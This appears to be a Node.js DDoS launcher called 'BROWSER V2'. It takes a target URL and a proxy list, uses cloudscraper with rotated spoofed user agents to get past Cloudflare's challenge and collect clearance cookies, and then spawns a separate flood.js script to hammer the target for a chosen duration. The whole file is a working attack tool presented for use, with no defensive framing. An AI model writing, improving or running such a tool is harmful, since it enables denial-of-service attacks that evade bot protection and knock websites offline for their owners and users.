const fs = require("fs");
const cloudscraper = require("cloudscraper");
const async = require("async");
const { exec } = require('child_process');
const { spawn } = require("child_process");
const chalk = require('chalk');

const errorHandler = error => console.log(error);
process.on("uncaughtException", errorHandler);
process.on("unhandledRejection", errorHandler);

Array.prototype.remove = function(item) {
    const index = this.indexOf(item);
    if (index !== -1) this.splice(index, 1);
    return item;
};

const userAgents = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/134.0.0.0 Safari/537.36 Edg/134.0.0.0',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/109.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 6.1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/109.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Linux; Android 14) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.5993.65 Mobile Safari/537.36',
    'Mozilla/5.0 (Linux; Android 14; SM-A205U) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.5993.65 Mobile Safari/537.36',
    'Mozilla/5.0 (Linux; Android 14; SM-A102U) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.5993.65 Mobile Safari/537.36',
    'Mozilla/5.0 (Linux; Android 14; SM-G960U) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.5993.65 Mobile Safari/537.36',
    'Mozilla/5.0 (Linux; Android 14; SM-N960U) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.5993.65 Mobile Safari/537.36',
    'Mozilla/5.0 (Linux; Android 14; LM-Q720) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.5993.65 Mobile Safari/537.36',
    'Mozilla/5.0 (Linux; Android 14; LM-X420) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.5993.65 Mobile Safari/537.36',
    'Mozilla/5.0 (Linux; Android 14; LM-Q710(FGN)) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.5993.65 Mobile Safari/537.36',
    'Mozilla/5.0 (iPhone; CPU iPhone OS 17_0_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1',
    'Mozilla/5.0 (iPhone; CPU iPhone OS 17_0_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/118.0.5993.69 Mobile/15E148 Safari/604.1',
    'Mozilla/5.0 (iPhone; CPU iPhone OS 17_0_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) FxiOS/118.0 Mobile/15E148 Safari/605.1.15',
    'Mozilla/5.0 (Linux; Android 10; HD1913) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.5993.65 Mobile Safari/537.36 EdgA/117.0.2045.53',
    'Mozilla/5.0 (Linux; Android 10; SM-G973F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.5993.65 Mobile Safari/537.36 EdgA/117.0.2045.53',
    'Mozilla/5.0 (Linux; Android 10; Pixel 3 XL) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.5993.65 Mobile Safari/537.36 EdgA/117.0.2045.53',
    'Mozilla/5.0 (Linux; Android 10; ONEPLUS A6003) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.5993.65 Mobile Safari/537.36 EdgA/117.0.2045.53',
    'Mozilla/5.0 (iPhone; CPU iPhone OS 17_0_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 EdgiOS/117.2045.65 Mobile/15E148 Safari/605.1.15'
];

const quancnc = {
    COLOR_RED: "\x1b[31m",
    COLOR_GREEN: "\x1b[32m",
    COLOR_YELLOW: "\x1b[33m",
    COLOR_RESET: "\x1b[0m",
    COLOR_PURPLE: "\x1b[35m",
    COLOR_CYAN: "\x1b[36m",
    COLOR_BLUE: "\x1b[34m",
    COLOR_BRIGHT_RED: "\x1b[91m",
    COLOR_BRIGHT_GREEN: "\x1b[92m",
    COLOR_BRIGHT_YELLOW: "\x1b[93m",
    COLOR_BRIGHT_BLUE: "\x1b[94m",
    COLOR_BRIGHT_PURPLE: "\x1b[95m",
    COLOR_BRIGHT_CYAN: "\x1b[96m",
    COLOR_BRIGHT_WHITE: "\x1b[97m",
    BOLD: "\x1b[1m",
    ITALIC: "\x1b[3m"
};

function randomElement(element) {
    return element[Math.floor(Math.random() * element.length)];
}

function colored(colorCode, text) {
    console.log(colorCode + text + quancnc.COLOR_RESET);
}

if (process.argv.length < 8) {
    console.clear();
    console.log(`
  ${chalk.cyanBright('BROWSER V2')} | Updated: May 6, 2025
    
    ${chalk.blueBright('Usage:')}
      ${chalk.redBright(`node ${process.argv[1]} <target> <duration> <threads browser> <threads flood> <rates> <proxy>`)}
      ${chalk.yellowBright(`Example: node ${process.argv[1]} https://example.com 400 5 2 30 proxy.txt`)}
`);
    process.exit(1);
}

const targetURL = process.argv[2];
const duration = parseInt(process.argv[3]);
const threads = parseInt(process.argv[4]);
const thread = parseInt(process.argv[5]);
const rates = process.argv[6];
const proxyFile = process.argv[7];
const urlObj = new URL(targetURL);
const sleep = duration => new Promise(resolve => setTimeout(resolve, duration * 1000));

if (!/^https?:\/\//i.test(targetURL)) {
    console.error('URL must start with http:// or https://');
    process.exit(1);
}

const readProxiesFromFile = (filePath) => {
    try {
        const data = fs.readFileSync(filePath, 'utf8');
        const proxies = data.trim().split(/\r?\n/);
        return proxies;
    } catch (error) {
        console.error('Error reading proxies file:', error);
        return [];
    }
};

const proxies = readProxiesFromFile(proxyFile);

async function launchRequestWithRetry(targetURL, browserProxy, attempt = 1, maxRetries = 2) {
    const userAgent = randomElement(userAgents);
    try {
        colored(quancnc.COLOR_YELLOW, `[INFO] Attempting request with proxy: ${browserProxy}`);
        const response = await cloudscraper.get(targetURL, {
            proxy: browserProxy,
            headers: {
                'User-Agent': userAgent,
                'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
                'Accept-Language': 'en-US,en;q=0.5',
                'Connection': 'keep-alive',
                'Upgrade-Insecure-Requests': '1'
            }
        });

        const cookies = response.headers['set-cookie'];
        if (!cookies || !cookies.some(cookie => cookie.includes('cf_clearance'))) {
            colored(quancnc.COLOR_RED, `[ERROR] Failed to get cf_clearance cookie with proxy: ${browserProxy}`);
            if (attempt < maxRetries) {
                colored(quancnc.COLOR_YELLOW, `[INFO] Retrying ${attempt + 1}/${maxRetries} with proxy: ${browserProxy}`);
                return await launchRequestWithRetry(targetURL, browserProxy, attempt + 1, maxRetries);
            }
            return null;
        }

        const cookieString = cookies.join('; ').trim();
        const title = response.body.match(/<title>(.*?)<\/title>/i)?.[1] || 'No Title';
        
        if (title === "Attention Required! | Cloudflare") {
            colored(quancnc.COLOR_RED, `[INFO] Blocked by Cloudflare with proxy: ${browserProxy}`);
            return null;
        }

        return {
            title: title,
            browserProxy: browserProxy,
            cookies: cookieString,
            userAgent: userAgent
        };
    } catch (error) {
        colored(quancnc.COLOR_RED, `[ERROR] Request failed with proxy ${browserProxy}: ${error.message}`);
        if (attempt < maxRetries) {
            colored(quancnc.COLOR_YELLOW, `[INFO] Retrying ${attempt + 1}/${maxRetries} with proxy: ${browserProxy}`);
            return await launchRequestWithRetry(targetURL, browserProxy, attempt + 1, maxRetries);
        }
        return null;
    }
}

let cookieCount = 0;

async function startthread(targetURL, browserProxy, task, done, retries = 0) {
    if (retries === 1) {
        const currentTask = queue.length();
        done(null, { task, currentTask });
        return;
    }

    try {
        const response = await launchRequestWithRetry(targetURL, browserProxy);
        if (response) {
            if (response.title === "Attention Required! | Cloudflare") {
                colored(quancnc.COLOR_RED, "[INFO] Blocked by Cloudflare. Exiting.");
                return;
            }
            if (!response.cookies) {
                colored(quancnc.COLOR_RED, `[ERROR] No cookies with proxy: ${browserProxy}`);
                return;
            }
            cookieCount++;
            const cookies = `[INFO] Title: ${response.title} | Proxy: ${browserProxy} | Total solve: ${cookieCount} | Cookies: ${response.cookies}`;
            colored(quancnc.COLOR_GREEN, cookies);

            try {
                spawn("node", [
                    "flood.js",
                    targetURL,
                    duration.toString(),
                    thread.toString(),
                    response.browserProxy,
                    rates,
                    response.cookies,
                    response.userAgent
                ]);
            } catch (error) {
                colored(quancnc.COLOR_RED, "[INFO] Error spawning flood.js: " + error.message);
            }

            done(null, { task });
        } else {
            await startthread(targetURL, browserProxy, task, done, retries + 1);
        }
    } catch (error) {
        console.log(`[ERROR] Error in startthread for proxy ${browserProxy}: ${error.message}`);
        await startthread(targetURL, browserProxy, task, done, retries + 1);
    }
}

const queue = async.queue(function(task, done) {
    startthread(targetURL, task.browserProxy, task, done);
}, threads);

queue.drain(function() {
    colored(quancnc.COLOR_RED, "[INFO] All proxies processed");
    process.exit(1);
});

async function main() {
    if (proxies.length === 0) {
        colored(quancnc.COLOR_RED, "[ERROR] No proxies found in file. Exiting.");
        process.exit(1);
    }
    for (let i = 0; i < proxies.length; i++) {
        const browserProxy = proxies[i];
        queue.push({ browserProxy: browserProxy });
    }
    setTimeout(() => {
        colored(quancnc.COLOR_YELLOW, "[INFO] Time's up! Cleaning up...");
        queue.kill();
        exec('pkill -f flood.js', (err) => {
            if (err && err.code !== 1) {
                // Handle error if needed
            } else {
                colored(quancnc.COLOR_GREEN, "[INFO] Successfully killed flood.js processes");
            }
        });
        exec('pkill -f chrome', (err) => {
            if (err && err.code !== 1) {
                // Handle error if needed
            } else {
                colored(quancnc.COLOR_GREEN, "[INFO] Successfully killed Chrome processes");
            }
        });
        setTimeout(() => {
            colored(quancnc.COLOR_GREEN, "[INFO] Exiting");
            process.exit(0);
        }, 5000);
    }, duration * 1000);
}

console.clear();
colored(quancnc.COLOR_GREEN, "[INFO] Running...");
colored(quancnc.COLOR_GREEN, `[INFO] Target: ${targetURL}`);
colored(quancnc.COLOR_GREEN, `[INFO] Duration: ${duration} seconds`);
colored(quancnc.COLOR_GREEN, `[INFO] Threads Browser: ${threads}`);
colored(quancnc.COLOR_GREEN, `[INFO] Threads Flooder: ${thread}`);
colored(quancnc.COLOR_GREEN, `[INFO] Rates Flooder: ${rates}`);
colored(quancnc.COLOR_GREEN, `[INFO] Proxies: ${proxies.length} | Filename: ${proxyFile}`);
main().catch(err => {
    colored(quancnc.COLOR_RED, "[ERROR] Main function error: " + err.message);
    process.exit(1);
});